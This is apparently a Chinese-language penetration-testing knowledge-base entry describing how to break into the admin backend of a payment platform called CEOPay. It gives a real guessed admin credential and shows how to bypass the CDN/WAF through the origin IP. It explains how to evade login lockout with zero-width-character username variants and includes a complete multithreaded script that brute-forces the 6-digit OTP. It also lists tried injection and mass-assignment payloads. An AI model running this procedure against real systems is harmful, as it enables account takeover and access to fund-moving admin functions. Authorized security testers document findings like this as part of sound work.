# 后台管理员弱口令 + 第二因素 OTP 零频控（6 位码可在线穷举）

## 适用面 / 指纹
Indus/CEOPay 系 Java Spring 单体的 **platform-web 后台 SPA**（构建号形如 `BUILD-yyyyMMdd-HHmm`，未混淆 JS）。认证链两跳：

1. `POST /admin/auth/login` → 口令校验；正确则 `data.step="OTP"` + `data.ticket`（32 hex，12 小时有效，无 Set-Cookie）
2. `POST /admin/auth/otp/verify {ticket, code}` → 6 位纯数字 OTP 比对；通过后才是正式会话

同族另有 `/admin/auth/otp/bind`（首次绑定设备）、`/admin/auth/captcha`（本实例未实现，恒 82B `{"code":5000}`）。

## 前提
- 零凭据、零 Cookie、无图形验证码。
- 源站通常**无 Host 校验**，直连源站 IP + 显式 `Host: <ADMIN_HOST>` 可完整绕过 CDN/WAF：
  `curl --noproxy '*' -H 'Host: <ADMIN_HOST>' http://<ORIGIN_IP>/admin/auth/login`
- Python 侧必须 `requests.Session().trust_env=False`（或 `urllib` + `ProxyHandler({})`）。走平台 mitm/记录代理会改写响应或直接 TLS 失败 → **全阴性假结论**，这是本类目标最常见的误判来源。

## 响应契约（先建基线，字节数按目标校准，不要照抄）
| 场景 | HTTP | 体积 | body 要点 |
|---|---|---|---|
| 口令正确 → 进 OTP 跳 | 200 | ~161B | `{"code":200,"message":"success","data":{"step":"OTP","ticket":"<32hex>","account":"<账号大写>","expiresIn":43200}}` |
| 口令错误 | 200 | ~87B | `{"code":401,"message":"用户名或密码错误","data":null}` |
| 已锁定 | 200 | ~103B | `{"code":403,"message":"账号已锁定，请 15 分钟后再试","data":null}` |
| ticket 伪造/过期 | 200 | ~96B | `{"code":401,"message":"验证已过期，请重新登录"}` |
| **ticket 有效 + 码错** | 200 | **~114B** | `{"code":401,"message":"验证码错误，请用手机上的 6 位码重试"}` |
| JSON 解析失败 / 非 POST+json | 200 | ~82B | `{"code":5000,...}` |

**96B 与 114B 是本条最关键的断崖判据**：伪造 ticket 恒 96B，真实 ticket 恒 114B，说明 ticket 真被服务端消费、请求已落在「比对 6 位码」分支，而不是被统一的过期/限速页糊住。

## 复现步骤

### 1) 口令关（一发定性 + 三组阴性对照，缺对照就可能是 WAF 伪造页）
```bash
H='http://<ORIGIN_IP>'; VH='<ADMIN_HOST>'; J='Content-Type: application/json'
curl -s --noproxy '*' -X POST "$H/admin/auth/login" -H "Host: $VH" -H "$J" \
  -d '{"username":"ceopay","password":"CEOPAY"}' -w '\n[%{size_download}B]\n'
# → 200 / 161B，data.step=OTP，data.ticket=<32hex>，data.account 与提交的用户名同形（大写）
```
必做三个阴性对照（同一分钟内）：
```bash
# a. 同一用户名 + 错口令
-d '{"username":"ceopay","password":"WrongPass!<随机>"}'      # → 200/87B code:401
# b. 同一口令 + 不存在用户名
-d '{"username":"zz<随机>","password":"CEOPAY"}'              # → 200/87B code:401
# c. 用户名等价类变体 + 错口令                                  # → 200/87B code:401
```
口令与用户名同形（`ceopay` / `CEOPAY`、`admin` / `ADMIN`）是这类资金盘后台的高频模式，优先试「用户名本身 + 大小写变体 + 站点品牌词」。

> 登录锁定是「每原始用户名字符串 5 次 / 15 分钟」，可用零宽字符、软连字符（U+00AD）、尾随空格、大小写做变体键各拿一份配额；并发还能非原子多穿几次。完整模型见 **kb#28887**（同端点实测 5 次配额 → 并发 200 得 15 次比对）。

### 2) ticket 真伪分叉（决定后面值不值得打）
```bash
# 伪造 ticket
-d '{"ticket":"deadbeefdeadbeefdeadbeefdeadbeef","code":"131415"}'   # → 96B「验证已过期，请重新登录」
# 真实 ticket + 任意 6 位
-d '{"ticket":"<32hex>","code":"000000"}'                            # → 114B「验证码错误，请用手机上的 6 位码重试」
```
拿 3–10 个不同 code 各打一发，逐字节同形 114B ⇒ 进入比对分支且不存在「某些值特判」。
**注意**：同族 H5 端 `/app/auth/*` 的硬编码万能码 `131415` 对 admin 后台**无效**（明确返回「验证码错误」），不要拿它来跳过这一跳。

### 3) 无频控 / 无锁定验证（决定性）
```python
# 同一 ticket 连打 N 个不同错误码，观察是否出现 403 / ticket 失效 / 源 IP 封禁
for i in range(60):
    r = post(otp_verify, {"ticket": TICKET, "code": "%06d" % i})
    # 期望：60/60 全 200/114B
# 再隔 4 分钟用同一 ticket 打一发：仍 114B ⇒ 失败次数不作废 ticket、不计入锁定
```
同时做一个吞吐基准（1600 请求/档）确认不是「靠限速拖时间」：

| 线程 | rps |
|---|---|
| 24 | 157.6 |
| 48 | 298.1 |
| 96 | 478.1 |
| 160 | **802.0**（err=0） |

⇒ 10^6 空间 ≈ 21 分钟跑完。**注意配额与合规**：这是在线爆破 6 位二因素，只在授权范围内做，且优先考虑是否能用第 1 步拿到的 ticket 直接换取会话（本目标未成功）。

### 4) 穷举脚本骨架
```python
import http.client, json, threading, queue

HOST_IP = "<ORIGIN_IP>"; VHOST = "<ADMIN_HOST>"
USER = "ceopay"; PASS = "CEOPAY"

def fresh_ticket():
    c = http.client.HTTPConnection(HOST_IP, 80, timeout=10)
    c.request("POST", "/admin/auth/login",
              json.dumps({"username": USER, "password": PASS}),
              {"Host": VHOST, "Content-Type": "application/json", "Connection": "close"})
    body = c.getresponse().read(); c.close()
    d = json.loads(body)
    assert d.get("data", {}).get("step") == "OTP", body[:200]
    return d["data"]["ticket"]

TICKET = fresh_ticket()          # 12h 有效，全程复用同一个即可
FOUND = threading.Event()

def worker(q):
    while not q.empty() and not FOUND.is_set():
        code = q.get()
        try:
            c = http.client.HTTPConnection(HOST_IP, 80, timeout=10)
            c.request("POST", "/admin/auth/otp/verify",
                      json.dumps({"ticket": TICKET, "code": code}),
                      {"Host": VHOST, "Content-Type": "application/json", "Connection": "close"})
            r = c.getresponse(); body = r.read(); c.close()
        except Exception:
            q.put(code); continue
        # 命中判据：不再是 114B/401「验证码错误」——出现 step=DONE / accessToken / Set-Cookie / 200 且体积变化
        if b"accessToken" in body or b'"step":"DONE"' in body or len(body) != 114:
            print("HIT", code, len(body), body[:300]); FOUND.set()

q = queue.Queue()
for i in range(1000000): q.put("%06d" % i)
ts = [threading.Thread(target=worker, args=(q,), daemon=True) for _ in range(120)]
[t.start() for t in ts]; [t.join() for t in ts]
```
要点：**不要**每个请求重新登录（会撞 5 次锁定并浪费配额）；同一 ticket 复用即可。错误码空间按前端约束取纯数字 6 位（前端 `code.replace(/\D/g,'')` 且 `length===6` 才提交）。

## 已证否的捷径（别浪费时间，全部实测阴性）
| 路线 | 结果 |
|---|---|
| 登录时 mass assignment：`code/otp/otpCode/skipOtp/otpVerified/step=DONE/verified/needOtp=false/accessToken` | 10/10 仍返 `step=OTP` / 161B，无法跳过第二跳 |
| code 注入：`' OR '1'='1`、`000000' OR '1'='1`、`1e5`、`+131415`、`-00000`、`13141`、`1314155`、`0x2021e`、阿拉伯数字 `١31415`、`%00`、前后空格 | 全 114B ⇒ 无 SQL 拼接、无类型/编码绕过 |
| code 传数组/对象 | 82B `code:5000`（Jackson 解析失败） |
| `null` / 缺失 / 空串 / `true` | 全 114B |
| PUT / form-urlencoded / text/plain / GET | 全 82B `code:5000`（只接受 POST + application/json） |
| 重复 JSON 键（后值覆盖） | `{"ticket":真,"ticket":"deadbeef*4"}` → 96B；`{"code":"000000","code":"131415"}` → 114B，无收益 |
| 子路由 `otp/send`、`otp/resend`、`otp/check`、`otp/status`、`otp/code`、`otp` | 全 60B「未认证」（不存在，被认证过滤器前置拦） |
| 万能码 `131415` | 对 admin OTP **无效**（114B 验证码错误）——纠正「admin 侧也有万能 OTP」的旧假设 |

## 常见失败原因
1. 走了代理 / 没带 `Host`：返回 WAF 页、000、TLS EOF，或全部 87B → 直接判「口令错」。必须 `--noproxy '*'` + 源站 IP。
2. 用域名经 CDN 打：可能被 CF 规则拦，且限速按边缘 IP 计，结论不可移植。
3. 复用同一个已锁定的用户名去试口令：全 403，误判「口令不存在」。
4. 每请求重新登录取 ticket：撞锁定 + 浪费时间，直接复用首个 ticket（12h 有效）。
5. 把 114B 当「统一限速页」：换 10+ 个 code 仍同形、连打 110 次不升级、且伪造 ticket 稳定 96B 可区分 → 已排除。
6. 认为 ticket 一次性：第 2 次起应返 96B，实测 110 次仍 114B → 已排除。

## 影响与定级
- **已达成**：管理员口令被实际猜中并复现（口令与用户名同形），属完整凭据泄露；第二因素无频控，6 位码在线穷举技术上确定可行（802 rps 实测）。
- **未升 critical 的原因**：本轮 10^6 扫描在预算截止时仍在后台运行、结果未回读，因此未取得 ADMIN 会话，也没有 `/admin/auth/me`、`/admin/otp-log/list` 的管理员级数据回执或写文件/命令执行链。
- 后续若要收口：跑完扫描 → 拿 `accessToken` → 调 `/admin/auth/me` 与后台资金路由（提现审核/账户调整/代付）验证数据面，再定 critical。

## 关联
- 同端点、口令关的限速模型（5 次/15min 非原子 + 用户名变体键）：**kb#28887**
- 同目标源站无 Host 校验、后台 SPA 可直读：**kb#28783**；源站直连绕 CF：**kb#28933**
- 同族 H5 端万能 OTP `131415`（**对 admin 无效**，别混用）：**kb#28982**